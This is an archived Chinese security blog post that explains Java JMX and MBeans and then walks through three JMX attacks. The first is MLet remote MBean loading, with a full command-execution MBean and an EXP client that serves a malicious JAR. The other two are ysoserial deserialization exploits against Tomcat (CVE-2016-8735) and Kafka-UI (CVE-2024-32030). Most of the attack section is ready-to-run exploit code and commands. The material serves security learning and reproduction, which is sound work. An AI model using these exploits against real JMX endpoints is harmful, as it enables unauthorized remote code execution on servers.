---
title: JMX
author: Z3n1th
blog_name: Z3n1th Blog
blog_url: https://z3n1th1.com/
source_url: https://z3n1th1.com/2025/09/jmx
published_at: '2025-09-04'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- Java
- JMX
- MBean
summary: Z3n1th blog
license: 版权归原作者所有
content_hash: sha256:7b567d6e0802c2ed027ff814cfb511b5cda6eda3ca918933fbaea3a190bf3e06
---

> **原文标题**：JMX
> **作者 / 博客**：Z3n1th（[Z3n1th Blog](https://z3n1th1.com/)）
> **原文链接**：<https://z3n1th1.com/2025/09/jmx>
> **发布日期**：2025-09-04 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## Concept

JMX 全称为 `Java Management Extensions`,就是 Java 管理拓展,用于管理和监控 Java 应用程序及其运行环境,提供了一套标准化的代理和服务,JMX 最常用在 JVM 的监测和管理如 JVM 内存,CPU 使用率,线程数,垃圾收集情况等,还可以用作日志级别的动态修改,最主要还是被用于做监控工具,如 JConsole 和 JVisualVM 能够通过 JMX 连接到 Java 应用,展示相关的监控信息和性能指标

![img_v3_02pq_69492bba-7f4d-411b-9caf-d4c02ec4413g.png](./images/01.webp)

**MBean**

JMX 是通过各种 MBean(Managed Bean)传递消息的,MBean 其实就是常说的 Java Bean,既然是 Bean 那里面就有一些属性和方法,外界就可以获取被管理的资源的状态和操纵 MBean 的行为,JMX 里面有四种类型的 MBean 分别是 `Standard MBean,Dynamic MBean,Open MBean,Model MBean`,JDK 提供的 MBean 主要在 `java.lang.management` 和 `javax.management` 包里面

Standard MBean: 常见的普通 Java MBean 是 JMX 中最常用的一种,主要在 `java.lang.management` 包里面,命令也必须遵循一定的规范如 MBean 为 Hello 则接口必须为 HelloMBean

Dynamic MBean: 由于已经存在 这种 MBean 而将其改造成标准 MBean 比较费力而且不切实际,所以就有了动态 MBean,Dynamic MBean 的接口在 `javax.management.DynamicMBean` 里面定义一些接口方法如动态获取属性、设置属性等。

Open MBean 和 Model MBean实际上它们也都是动态 MBean,Open MBean 与其它动态 MBean 的区别在于前者对其公开接口的参数和返回值有所限制,只能是基本类型或者 `javax.management.openmbean` 包内的 `ArrayType`、`CompositeType`、`TarbularType` 等类型,主要是考虑到管理系统的分布可能远端管理系统甚至 MBServer 层都没有 MBean 接口中特殊的类

## Environment Setup

可以本地简单的实现一个 JMX 的 demo,文件结构如下

```java
├── HelloWorld.java
├── HelloWorldMBean.java
└── jmxDemo.java
```

HelloWorldMBean.java

```java
package org.example;

public interface HelloWorldMBean {
    public void sayhello();
    public int add(int x, int y);
    public String getName();
}
```

​
HelloWorld.java

```java
package org.example;

public class HelloWorld implements HelloWorldMBean{
    private String name = "AAA";
    @Override
    public void sayhello() {
        System.out.println("hello world" + this.name);
    }

    @Override
    public int add(int x, int y) {
        return x + y;
    }

    @Override
    public String getName() {
        return this.name;
    }
}
```

​
jmxDemo.java

```java
package org.example;

import javax.management.MBeanServer;
import javax.management.ObjectName;
import javax.management.remote.JMXConnectorServer;
import javax.management.remote.JMXConnectorServerFactory;
import javax.management.remote.JMXServiceURL;
import java.lang.management.ManagementFactory;
import java.rmi.registry.LocateRegistry;
import java.rmi.registry.Registry;

public class jmxDemo {
    public static void main(String[] args) throws Exception {
        // 获取平台 MBeanServer
        MBeanServer mBeanServer = ManagementFactory.getPlatformMBeanServer();

        // 注册一个简单的 MBean
        ObjectName mbsName = new ObjectName("test:type=HelloWorld");
        HelloWorld mbean = new HelloWorld();
        mBeanServer.registerMBean(mbean, mbsName);

        // 创建一个 RMI Registry
        Registry registry = LocateRegistry.createRegistry(1099);

        // 构造 JMXServiceURL，绑定创建的 RMI
        JMXServiceURL jmxServiceURL = new JMXServiceURL(
                "service:jmx:rmi:///jndi/rmi://localhost:1099/jmxrmi"
        );

        // 构造 JMXConnectorServer，关联 mBeanServer
        JMXConnectorServer jmxConnectorServer =
                JMXConnectorServerFactory.newJMXConnectorServer(jmxServiceURL, null, mBeanServer);
        jmxConnectorServer.start();
        System.out.println("JMXConnectorServer is ready");

        System.out.println("press any key to exit.");
        System.in.read();
    }
}
```

​
其中

`Probe Level`: 创建了 HelloWorldMBean 实例 mbean

`Agent Level`: 创建了 MBeanServer 实例 mbs

`Remote Management Level`: 创建了`JMXServiceURL`，绑定到本地 1099 rmi，关联到MBeanServer mbs

## Vulnerability

1.通过 MLet 进行攻击,属于是 jmx 的特性+mbean 的利用

MLet: MLet 是 `javax.management.loading.MLet`,是一种用于管理 Java MBean 的机制,能够从远程 URL 加载和注册 MBean,它是 `URLClassLoader` 的一个子类,该 mbean 有个 `getMBeansFromURL` 的方法,它支持动态加载 Java 类和能从指定的远程 URL 加载一个 MLet 文本文件,该文件列出了要加载的 MBean 的详细信息,每个 MBean 的信息通过 MLet 标签单独指定,MLet 服务会解析 MLet 文本文件,加载并注册其中定义的 MBean从而实现动态管理

攻击流程:

1.启动托管 MLet 和含有恶意 MBean 的 JAR 文件的 Web 服务器

2.使用JMX在目标服务器上创建 MBean, `javax.management.loading.MLet` 的实例

3.调用 MBean 实例的 `getMBeansFromURL` 方法将 Web 服务器 URL 作为参数进行传递,JMX 服务将连接到http服务器并解析MLet文件

4.JMX 服务下载并归档 MLet 文件中引用的 JAR 文件,使恶意 MBean 可通过 JMX 获取

5.攻击者最终调用来自恶意 MBean 的方法

EvilMBean.java

```java
package org.example;

/**
 * 定义MBean接口和用来执行命令的方法
 */
public interface EvilMBean {
    public String runCommand(String cmd);
}
```

Evil.java

```java
package org.example;

import java.io.BufferedReader;
import java.io.InputStreamReader;

/**
 * 类名要与实现的接口的前缀一样
 */
public class Evil implements EvilMBean {
    public String runCommand(String cmd) {
        try {
            Runtime rt = Runtime.getRuntime();
            Process proc = rt.exec(cmd);
            BufferedReader stdInput = new BufferedReader(new InputStreamReader(proc.getInputStream()));
            BufferedReader stdError = new BufferedReader(new InputStreamReader(proc.getErrorStream()));
            String stdout_err_data = "";
            String s;
            while ((s = stdInput.readLine()) != null) {
                stdout_err_data += s + "\n";
            }
            while ((s = stdError.readLine()) != null) {
                stdout_err_data += s + "\n";
            }

            proc.waitFor();
            return stdout_err_data;
        } catch (Exception e) {
            return e.toString();
        }
    }
}
```

然后打包为 JAR 包,我这里用 `Build Artifacts`,在 `Project Structure` 里面设置

![img_v3_02pq_df709a90-e3d7-410b-9961-d434a2613dcg.png](./images/02.webp)

![img_v3_02pq_2d4f8b46-6b33-458c-8755-c9bb699909ag.png](./images/03.webp)

然后直接选择 `Build Artifacts` 就行,然后用这个 EXP

```java
import com.sun.net.httpserver.HttpExchange;
import com.sun.net.httpserver.HttpHandler;
import com.sun.net.httpserver.HttpServer;

import javax.management.MBeanServerConnection;
import javax.management.ObjectInstance;
import javax.management.ObjectName;
import javax.management.remote.JMXConnector;
import javax.management.remote.JMXConnectorFactory;
import javax.management.remote.JMXServiceURL;
import java.io.*;
import java.net.InetAddress;
import java.net.InetSocketAddress;
import java.util.HashSet;
import java.util.Iterator;

public class EXP {
    private static String JARNAME = "JMXexp.jar";
    private static String OBJECTNAME = "MLetCompromise:name=evil,id=1";
    private static String EVILCLASS = "Evil";

    public static void main(String[] args) {
        try {
            HttpServer server = HttpServer.create(new InetSocketAddress(4141), 0);
            server.createContext("/mlet", new MLetHandler());
            server.createContext("/" + JARNAME, new JarHandler());
            server.setExecutor(null);
            server.start();
            connectAndOwn("127.0.0.1", "1099", "id");

            server.stop(0);
        } catch (IOException e) {
            e.printStackTrace();
        }
    }

    static void connectAndOwn(String serverName, String port, String command) {
        try {
            //建立连接
            JMXServiceURL u = new JMXServiceURL("service:jmx:rmi:///jndi/rmi://" + serverName + ":" + port + "/jmxrmi");
            System.out.println("URL: " + u + ", connecting");

            JMXConnector c = JMXConnectorFactory.connect(u, null);
            System.out.println("Connected: " + c.getConnectionId());

            MBeanServerConnection m = c.getMBeanServerConnection();

            ObjectInstance evil_bean = null;
            try {
                evil_bean = m.getObjectInstance(new ObjectName(OBJECTNAME));
            } catch (Exception e) {
                evil_bean = null;
            }

            if (evil_bean == null) {
                System.out.println("Trying to create bean...");
                ObjectInstance evil = null;
                try {
                    evil = m.createMBean("javax.management.loading.MLet", null);
                } catch (javax.management.InstanceAlreadyExistsException e) {
                    evil = m.getObjectInstance(new ObjectName("DefaultDomain:type=MLet"));
                }

                System.out.println("Loaded " + evil.getClassName());
                Object res = m.invoke(evil.getObjectName(), "getMBeansFromURL",
                        new Object[] {String.format("http://%s:4141/mlet", InetAddress.getLocalHost().getHostAddress())},
                        new String[] {String.class.getName()}
                );
                HashSet res_set = (HashSet)res;
                Iterator itr = res_set.iterator();
                Object nextObject = itr.next();
                if (nextObject instanceof Exception) {
                    throw ((Exception)nextObject);
                }
                evil_bean = ((ObjectInstance)nextObject);
            }
            System.out.println("Loaded class: " + evil_bean.getClassName() + " object " + evil_bean.getObjectName());
            System.out.println("Calling runCommand with: " + command);
            Object result = m.invoke(evil_bean.getObjectName(), "runCommand", new Object[]{command}, new String[]{String.class.getName()});
            System.out.println("Result: " + result);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    static class MLetHandler implements HttpHandler {
        public void handle(HttpExchange t) throws IOException {
            /**
             * mlet 标签
             * <MLET
             * CODE = class | OBJECT = serfile
             * ARCHIVE = "archiveList"
             * [CODEBASE = codebaseURL]
             * [NAME = mbeanname]
             * [VERSION = version]
             * >
             * [arglist]
             * </MLET>
             */
            String respone = String.format("<HTML><mlet code=%s archive=%s name=%s></mlet></HTML>", EVILCLASS, JARNAME, OBJECTNAME);
            System.out.println("Sending mlet: " + respone + "\n");
            t.sendResponseHeaders(200, respone.length());
            OutputStream os = t.getResponseBody();
            os.write(respone.getBytes());
            os.close();
        }
    }

    static class JarHandler implements HttpHandler {
        public void handle(HttpExchange t) throws IOException {
            System.out.println("Request made for JAR...");
            File file = new File("/Users/admin/Study/Java/JMX/JMXexp/JMXexp.jar");
            byte[] bytearray = new byte[(int)file.length()];
            FileInputStream fis = new FileInputStream(file);
            BufferedInputStream bis = new BufferedInputStream(fis);
            bis.read(bytearray, 0 , bytearray.length);
            t.sendResponseHeaders(200, file.length());
            OutputStream os = t.getResponseBody();
            os.write(bytearray, 0, bytearray.length);
            os.close();
        }
    }
}
```

最后的文件结构和执行结果如下

![img_v3_02pq_f65f8b21-8e82-45e9-8e76-b0d1b69fc86g.png](./images/04.webp)

2.JMX 反序列化漏洞

其实是 JDK 的洞(JMX 导致的),但是由于 Tomcat 没有及时打补丁所以这个漏洞被披露在 Tomcat 中,该漏洞的底层原因是由于 Tomcat 在配置 JMX 做监控时使用了 `JmxRemoteLifecycleListener()` 方法,漏洞利用前置条件为 `JmxRemoteLifecycleListener` 监听的 10001 和 10002 端口被开放。

**影响版本**

Apache Tomcat 9.0.0.M1 - 9.0.0.M11

Apache Tomcat 8.5.0 - 8.5.6

Apache Tomcat 8.0.0.RC1 - 8.0.38

Apache Tomcat 7.0.0 - 7.0.72

Apache Tomcat 6.0.0 - 6.0.47

**环境搭建**

需要添加一个 listener 和 `catalina.sh` 和两个 jar 包,很多流程就不赘述了,这里 docker 的环境可以直接用这个[链接](https://github.com/Drun1baby/CVE-Reproduction-And-Analysis/tree/main/Apache/Tomcat/CVE-2016-8735)

**漏洞复现**

```bash
java -cp ysoserial-all.jar ysoserial.exploit.RMIRegistryExploit localhost 10001 Groovy1 "touch /tmp/success"
```

漏洞触发点在 `org.apache.catalina.mbeans.JmxRemoteLifecycleListener #createServer`, `registry.bind()` 调用反序列化接着通过 Grovvy1 链触发,也适用 RMI 协议来打的

3.利用 Mlet 的方式动态加载 MBean

上面在讲 Mlet 攻击的时候提到Mlet 是通过加载远程的 jar 包调用里面的 codebase 来 rce 的,而 JMX 调用远程 MBean 方法有以下流程：

1.`MBean name、MBean Function Name、params` 发送给远程的 `RMI Server`,其中 `params` 需要先统一转换为 `MarshalledObject` 通过 `readObject` 转换为字符串

2.`RMI Server` 监听到网络请求包含 `MBean name、MBean Function Name、 params`,其中 `params` 经过 `MarshalledObject.readObject()` 反序列化再通过invoke调用原函数。

所以这里只需要我们恶意构造 String 进行反序列化就可以进行攻击,在 ysoserial 中这个类为 `JMXInvokeMBean`

```java
package ysoserial.exploit;

import javax.management.MBeanServerConnection;
import javax.management.ObjectName;
import javax.management.remote.JMXConnector;
import javax.management.remote.JMXConnectorFactory;
import javax.management.remote.JMXServiceURL;

import ysoserial.payloads.ObjectPayload.Utils;

/**
 * Utility program for exploiting RMI based JMX services running with required
 * gadgets available in their ClassLoader.
 *
 * Attempts to exploit the service by invoking a method on an exposed MBean,
 * passing the payload as argument.
 */
public class JMXInvokeMBean {

    public static void main(String[] args) throws Exception {

        if (args.length < 4) {
            System.err.println(JMXInvokeMBean.class.getName()
                    + " <host> <port> <payload_type> <payload_arg>");
            System.exit(-1);
        }

        // Build the JMX service URL
        JMXServiceURL url = new JMXServiceURL(
                "service:jmx:rmi:///jndi/rmi://" + args[0] + ":" + args[1] + "/jmxrmi");

        // Connect to the JMX service
        JMXConnector jmxConnector = JMXConnectorFactory.connect(url);
        MBeanServerConnection mbeanServerConnection = jmxConnector.getMBeanServerConnection();

        // Create the payload object
        Object payloadObject = Utils.makePayloadObject(args[2], args[3]);

        // Choose a target MBean to invoke
        ObjectName mbeanName = new ObjectName("java.util.logging:type=Logging");

        // Invoke a method on the MBean with the malicious payload
        mbeanServerConnection.invoke(
                mbeanName,
                "getLoggerLevel",
                new Object[] { payloadObject },
                new String[] { String.class.getCanonicalName() }
        );

        // Close the connection
        jmxConnector.close();
    }
}
```

两种漏洞思路都很类似都是 RMI 去打反序列化不过一个是利用 `RMIxxx.bind()` 另外一种是在用 `jmx:rmi//` 协议去打

3.[CVE-2024-32030](https://securitylab.github.com/advisories/GHSL-2023-229_GHSL-2023-230_kafka-ui/#/) Kafka-UI 反序列化漏洞

Kafka UI API 允许用户通过指定网络地址和端口连接到不同的 Kafka brokers,作为一个独立的功能,它还提供了通过连接到其 JMX 端口监视 Kafka brokers 性能的能力。CVE-2024-32030 中由于默认情况下 Kafka UI 未开启认证授权,攻击者可构造恶意请求利用后台功能执行任意代码控制服务器

环境的搭建可以看这篇[文章](https://www.freebuf.com/vuls/406400.html),漏洞复现也可以直接用 ysoserial 直接打,起一个恶意的 JMX 服务

```bash
git clone https://github.com/artsploit/ysoserial/
cd ysoserial && git checkout scala1
mvn package -D skipTests=true #make sure you use Java 8 for compilation, it might not compile with recent versions
java -cp target/ysoserial-0.0.6-SNAPSHOT-all.jar ysoserial.exploit.JRMPListener 1718 Scala1 "org.apache.commons.collections.enableUnsafeSerialization:true"
```

开启之后用 Kafka-UI 去连接 JMX,第一步先开启 `org.apache.commons.collections.enableUnsafeSerialization:true`，再进行 CC 的反序列化,随后第二步直接使用 CC 链打

```bash
java -cp ysoserial-0.0.6-SNAPSHOT-all.jar ysoserial.exploit.JRMPListener 1718 CommonsCollections7 "touch /tmp/pwnd2.txt"
```

漏洞的入口点在 `com.provectus.kafka.ui.controller.ClustersController#updateClusterInfo`,最终的触发点是在 `com.provectus.kafka.ui.service.metrics.JmxMetricsRetriever#retrieveSync` 方法,然后后面就是 RMI

参考链接

<https://juejin.cn/post/6856949531003748365>

<https://github.com/k1n9/k1n9.github.io/blob/aeeb609fe6a25d67bc2dc5f990a501368fb25409/_posts/2017-08-24-attack-jmx-rmi.md>

<https://www.freebuf.com/vuls/406400.html>
